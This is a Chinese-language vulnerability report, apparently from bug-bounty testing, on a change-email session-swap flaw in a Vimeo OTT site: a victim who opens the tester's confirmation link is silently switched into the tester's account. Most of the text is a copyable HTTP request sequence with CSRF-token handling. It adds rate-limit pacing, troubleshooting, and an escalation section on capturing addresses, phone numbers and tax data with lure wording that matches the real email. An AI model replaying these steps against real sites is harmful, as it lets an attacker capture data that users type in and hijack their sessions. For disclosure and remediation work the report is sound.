# Vimeo OTT（watch.bands.com）change-email 会话交换 → 受害者输入资料静默归入验证者账号

## 0. 一句话原理

`GET /change-email?message=<base64payload>--<hmac>` 是"确认改邮箱"的落地链接，服务端只校验 token 本身（签名 + 单次），
**不校验点击者与发起变更的会话是否一致**，并且它的实现是"把当前请求的会话重新签发为发起变更账号的会话"
（`Set-Cookie: _session=<新值>; domain=.bands.com` + `302 /settings`）。
于是：已登录受害者点开验证者的确认链接后，浏览器里的 `_session` 静默变成验证者账号；
受害者接着在页面上"填写资料"，那些字段就写进了验证者的 customer 对象。

链：CSRF/会话交换（finding #5487）→ 数据归属后果（本条）→ 可作为「静默获取用户资料」链路。

## 1. 前置条件（缺一不可）

| 条件 | 说明 |
|---|---|
| 两个账号 | A = 验证者，B = 受害者模拟。`POST /registration.json` 自注册，`captcha_token=null` 可过 |
| A 的收件权 | 确认信从 `support@vhx.tv` 发往 **A 变更前的当前邮箱**（不是新邮箱） |
| B 已登录 | 受害者浏览器已持有 watch.bands.com 的 `_session` |
| 限速 | 目标对单 IP 明显限速，实测单请求间隔 ≥6s 稳定 |

## 2. 请求序列（可照抄）

### 2.1 取 A 的登录 CSRF

```http
GET /login HTTP/2
Host: watch.bands.com
Accept: text/html

→ 200，HTML 中 <meta name="csrf-token" content="...">
```

### 2.2 A 登录

```http
POST /login.json HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <meta csrf-token>
X-Requested-With: XMLHttpRequest
Origin: https://watch.bands.com

{"email":"<A 邮箱>","password":"<A 口令>"}

→ 200 {"user":{"name":"<A 昵称>","email":"<A 邮箱>"}}
  Set-Cookie: _session=<v1>; domain=.bands.com
```

### 2.3 取 PATCH 用 CSRF + 记录支付字段现状

```http
GET /settings/manage/account HTTP/2
Host: watch.bands.com
Cookie: _session=<v1>

→ 200，data-props 内含 csrfToken、account、
   settings.paymentMethod={"cardLastFour":null,"cardType":null,"paymentMethodType":"credit_card"}
```

> `data-props` 里那个 `csrfToken` 才是 PATCH 要用的；登录页 meta 的 csrf 只对登录接口有效。

### 2.4 A 发起邮箱变更（触发确认信）

```http
PATCH /customer_settings/account HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <data-props csrfToken>
X-Requested-With: XMLHttpRequest
Origin: https://watch.bands.com
Cookie: _session=<v1>

{"account":{"email":"<A 新邮箱>"}}

→ 200 {"name":"<A 昵称>","email":"<A 旧邮箱>"}   # email 未即时生效，等确认
```

邮件侧取链接：

```
主题: Confirm your new email address for Bands
发件人: support@vhx.tv
正文中的 https://watch.bands.com/change-email?message=<payload>--<hmac>
```

### 2.5 交换前先确认 B 的会话是 B 自己（阴性/阳性对照）

```http
GET /customer_settings/account HTTP/2
Host: watch.bands.com
Accept: application/json
Cookie: _session=<B>

→ 200 {"name":"<B 昵称>","email":"<B 邮箱>"}
```

### 2.6 ★ 受害者侧：在被登录会话中直接打开确认链接

```http
GET /change-email?message=<A 的 token> HTTP/2
Host: watch.bands.com
Cookie: _session=<B>

→ 302 Location: https://watch.bands.com/settings
  Set-Cookie: _session=<v2>; domain=.bands.com
```

不需要 CSRF token、不需要 Origin/Referer 校验。

### 2.7 判定会话交换成功

```http
GET /customer_settings/account HTTP/2
Host: watch.bands.com
Accept: application/json
Cookie: _session=<v2>

→ 200 {"name":"<A 昵称>","email":"<A 邮箱>"}     # B 的会话已经是 A 了
```

### 2.8 被劫会话重新取 CSRF（无需受害者任何原凭证）

```http
GET /checkout/bands/purchase HTTP/2
Host: watch.bands.com
Cookie: _session=<v2>

→ 200，data-props 含 csrfToken、account{ id: <A customer id> }
```

### 2.9 受害者在被劫会话里"填写资料"

```http
PATCH /customer_settings/account HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <交换后会话的 data-props csrfToken>
X-Requested-With: XMLHttpRequest
Origin: https://watch.bands.com
Cookie: _session=<v2>

{"account":{"name":"<canary 值>"}}

→ 200 {"name":"<canary 值>","email":"<A 邮箱>"}
```

### 2.10 验证者用全新干净会话读回（证明归属与持久性）

```http
POST /login.json HTTP/2
Host: watch.bands.com
Content-Type: application/json
X-CSRF-Token: <干净会话 /login 的 meta csrf>

{"email":"<A 邮箱>","password":"<A 口令>"}

→ 200 {"user":{"name":"<canary 值>", ...}}
```

```http
GET /customer_settings/account HTTP/2
Host: watch.bands.com
Accept: application/json
Cookie: _session=<全新会话>

→ 200 {"name":"<canary 值>","email":"<A 邮箱>"}
```

干净会话能读到 canary ⇒ 数据确实落在 A 的 customer 对象上，不是受害者本地状态。

## 3. 判据汇总

| 观察点 | 成立 |
|---|---|
| `/change-email` 响应 | 302 → `/settings` **且** 回 `Set-Cookie: _session=`
| 交换后 `GET /customer_settings/account` | 返回 A 的 name/email |
| 交换后 PATCH name | 200 且回显 canary |
| 干净会话登录 A 后读回 | 200 且仍是 canary |
| 反向核对 | B 自己的 customer 记录未变，无 B 既有资料流向 A |

## 4. 已知边界（实测，不要夸大）

1. 只捕获受害者在**被劫会话中当场输入**的字段；受害者历史已有资料**不会**流向验证者。
2. `email` 字段 PATCH 返回 200 但值不变：需二次确认信（发往账号当前邮箱）才生效，属"部分可写"。
3. `name` 等即时字段直接生效。
4. `paymentMethod` 各字段在展示层恒为 `null`（本类账号未绑卡，**未做**录卡实测）。
5. 确认链接单次有效：被任何一方提前访问即失效，需要重新触发 2.4。

## 5. 常见失败原因

- 链接失效/被扫：重新走 2.4 拿新信。
- 收不到确认信：邮箱变更请求没落地（多半是 CSRF 用了登录页那个而不是 data-props 的）。
- 受害者未登录时点击：观察面不同，先看 302/`Set-Cookie` 再下结论，别直接判失败。
- 请求频率过高被限速/风控：间隔 ≥6s，单发不重放。
- 用前端路由跳转代替真实直达 host：会丢掉 Set-Cookie 的观察，务必对 `watch.bands.com` 直连。

## 6. 升级/延展

- 若目标站点把用户资料（收货地址、手机号、税务信息）放在同一 customer 对象且即时可写，同法可扩大捕获面。
- 该交换还能与已登录态的写接口（订阅、地址、通知偏好）串联，做"受害者操作落在验证者账号下"的完整证据链。
- 落地页诱导文案：`Confirm your new email address for Bands` —— 与真实邮件主题一致，受害者侧识别成本低。
